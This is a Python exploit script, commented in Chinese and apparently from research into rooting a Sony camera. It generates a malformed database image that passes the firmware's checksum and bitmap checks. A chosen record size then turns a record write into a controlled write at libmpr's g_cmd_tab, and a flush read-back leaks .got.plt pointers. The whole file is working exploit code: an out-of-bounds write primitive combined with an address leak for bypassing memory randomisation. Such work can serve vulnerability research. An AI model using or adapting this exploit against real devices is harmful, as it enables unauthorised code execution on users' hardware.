#!/usr/bin/env python3
"""卡 A: sd-sidb-validation 合法 type-2 布局 + 安全写点 (g_cmd_tab 头部) + GOT 泄露块.

布局来源: runtime/research/sd-sidb-validation/build-repair-db.py (前人 unicorn 全链验证)
改动: R 重编码 → idx1 写点从 strnlen@got 改为 libmpr+0x42dc00 (g_cmd_tab 死表头,
      写后永不读 → 不死机); 写点所在 16KiB flush 块 = [libmpr+0x42C000, +0x4000)
      覆盖 .got.plt 尾 [0x42C000,0x42db30) → flush 越界读回 = GOT 指针泄露.

位图规则 (PROBE5 教训): idx 必须 < 393216 (位图区 48KB×8).
"""
import hashlib
import struct
import sys
sys.path.insert(0, "/home/choco/Downloads/20261009sony7c2/final/a7m5-qemu/runtime/research/sd-sidb-validation/e2e")
sys.path.insert(0, "/home/choco/Downloads/20261009sony7c2/final/a7m5-re/report/2026-11-10-root-vuln/sidb/e2e")
import gen_db

DELTA = 0x61de8000            # QEMU modal; PROBE1 死机暗示真机可能一致 (待卡A验证)
TARGET = 0x42dc00             # g_cmd_tab 死表头 (唯一消费者 mpr::dbg::init 开机已跑)
REC_BASE = gen_db.REC_BASE    # 0x10000
PAYLOADSIZE = 0x90
BITMAP_MAX_IDX = 393215       # 位图区 [0x4000,0x10000) 48KB

# ---- 几何 ----
R = (DELTA + TARGET - REC_BASE - 37) & 0xFFFFFFFF
assert R & 1, "R 必须奇数 (idx↔偏移双射)"
IDX_GOT = 1                   # Create 分配 (FindNextIndex: bit0 置位, bit1 空闲)
PATH_RECORD = b"/PRIVATE/M4ROOT/CLIP/C0062.MP4"   # 卡上真实文件

# 32B 内容: offset21..24 被 helper 掩码成 "****", offset26=2f 保留, offset27..31=标记
MARK = b"PWNA!"
assert len(MARK) == 5
GOT32 = b"PROBE06-A" + b"A" * 12 + b"0000" + b"A" + b"/" + MARK
assert len(GOT32) == 32

# ---- 池内 idx 搜索 (R 变化后 527/587 的落点失效, 重找) ----
# 约束: idx < 65536 (根记录 ref 是 u16, bit16 在 rec[0x5C] 保持 0)
Rinv = pow(R, -1, 1 << 32)
def find_pool_idx(avoid, want_min=0x20000, want_max=0x9F0000):
    for target in range(want_min, want_max, 0x10):
        idx = ((target - REC_BASE) * Rinv) & 0xFFFFFFFF
        if idx <= 2 or idx in avoid or idx > 0xFFFF:
            continue
        if REC_BASE + (idx * R & 0xFFFFFFFF) == target:
            return idx, target
    raise RuntimeError("no idx found")

IDX_PATH, path_off = find_pool_idx(avoid={0, 1})
IDX_STR, str_off = find_pool_idx(avoid={0, 1, IDX_PATH})
COUNT = max(IDX_PATH, IDX_STR) + 1
# 第二条 Create 防护: 预置位 idx2 之后第一个空位链条不落未知区 — 简化: 预置 idx3 的落点也验一次
IDX3_GUESS = 3
off3 = REC_BASE + (IDX3_GUESS * R & 0xFFFFFFFF)

def put16(buf, off, v): buf[off:off+2] = struct.pack("<H", v)
def put32(buf, off, v): buf[off:off+4] = struct.pack("<I", v)
def u16(buf, off): return struct.unpack_from("<H", buf, off)[0]

def put_string(img, index, value):
    off = REC_BASE + (index * R & 0xFFFFFFFF)
    img[off] = 1
    put32(img, off + 4, 0xFFFFFFFF)
    put16(img, off + 8, (len(value) << 1) | 1)
    img[off + 10:off + 10 + len(value)] = value
    img[off + 10 + len(value)] = 0

def build():
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    put16(img, gen_db.OFF_VER, 1)
    put32(img, gen_db.OFF_SIZE, gen_db.FILESIZE)
    put32(img, gen_db.OFF_RECSIZE, R)
    put32(img, gen_db.OFF_PAYLOAD, PAYLOADSIZE)
    put32(img, gen_db.OFF_STRBLK, 0x95)
    put32(img, gen_db.OFF_BINBLK, 0x1000)
    put32(img, gen_db.OFF_ARRBLK, 0x1000)
    put32(img, gen_db.OFF_COUNT, COUNT)
    put32(img, gen_db.HINT, 0)

    # 根记录 idx0 (type-2 修复候选, 前人布局原样)
    root = REC_BASE
    img[root] = 0
    put16(img, root + 4, 2)
    img[root + 6] = 0x08
    img[root + 7] = 2                 # internal_type 2
    put16(img, root + 0x0E, 4)
    put16(img, root + 0x50, IDX_PATH)
    put16(img, root + 0x52, IDX_STR)
    put16(img, root + 0x54, 0)
    put16(img, root + 0x56, 0)
    img[root + 0x5C] = 0
    put_string(img, IDX_PATH, PATH_RECORD)
    put_string(img, IDX_STR, GOT32)

    for i in (0, IDX_PATH, IDX_STR):
        img[gen_db.BITMAP + (i >> 3)] |= 1 << (i & 7)
        off = REC_BASE + (i * R & 0xFFFFFFFF)
        put16(img, off + PAYLOADSIZE,
              gen_db.calc_checksum(img, off, PAYLOADSIZE) % gen_db.MOD_REC)

    for i in range(15):
        off = gen_db.BITMAP + i * 0x400
        put32(img, gen_db.CHUNK_CK + 4 * i,
              gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, start, length in ((gen_db.CK0, 0, 0x3FFC),
                              (gen_db.CK1, 0x7C40, 0x3BC),
                              (gen_db.CK2, 0x8000, 0x3FFC),
                              (gen_db.CK3, 0xC000, 0x3FFC)):
        put32(img, ck, gen_db.calc_checksum(img, start, length) % gen_db.MOD_HDR)
    return bytes(img)

def verify(img):
    assert len(img) == gen_db.FILESIZE and img[:16] == gen_db.MAGIC
    assert struct.unpack_from("<I", img, gen_db.OFF_RECSIZE)[0] == R
    # 位图区完整性: 置位 idx 全部 < 393216
    for i in (0, IDX_PATH, IDX_STR):
        assert i <= BITMAP_MAX_IDX
        assert img[gen_db.BITMAP + (i >> 3)] & (1 << (i & 7))
        off = REC_BASE + (i * R & 0xFFFFFFFF)
        assert u16(img, off + PAYLOADSIZE) == gen_db.calc_checksum(img, off, PAYLOADSIZE) % gen_db.MOD_REC
    assert not (img[gen_db.BITMAP] & 2)   # bit1 空闲 → Create idx1
    assert gen_db.find_next_index(img, COUNT, 0) == 1
    # 写点几何
    base1 = REC_BASE + R
    content = base1 + 10
    assert content + 27 == DELTA + TARGET
    # flush 块覆盖 .got.plt 尾
    blk_start = base1 & ~0x3FFF
    leak_src = blk_start - DELTA          # libmpr 内偏移
    assert leak_src == 0x42C000, hex(leak_src)
    # 池内记录不越界
    for i in (IDX_PATH, IDX_STR):
        off = REC_BASE + (i * R & 0xFFFFFFFF)
        assert 0x10000 < off < gen_db.FILESIZE - 0x400, hex(off)
    return True

if __name__ == "__main__":
    img = build()
    verify(img)
    out = sys.argv[1] if len(sys.argv) > 1 else "DATABASE.CARDA.BIN"
    open(out, "wb").write(img)
    print(f"""R           = {R:#x} (奇数)
写点几何     : idx1 → libmpr+{TARGET:#x} (g_cmd_tab 死表头, 内容 [{TARGET-27:#x},{TARGET+5:#x}))
flush 泄露块 : 池内 [{R + REC_BASE & ~0x3FFF:#x}, +0x4000) ← 读回 libmpr [0x42C000, 0x430000)
              = .got.plt 尾 [0x42C000, 0x42db30) ~3.4KB 指针 + g_cmd_tab 头
池内 idx    : path={IDX_PATH}→{path_off:#x}, str={IDX_STR}→{str_off:#x} (均 < 393216 位图区)
count       = {COUNT}
32B 内容     : {GOT32!r}
idx3 预估   : {off3:#x} ({'池内' if off3 < 0xa00000 else '越界 ' + hex(off3 - DELTA) + ' — 若第二条 Create 发生落点在此'})
文件        : {out}  sha256={hashlib.sha256(img).hexdigest()}""")
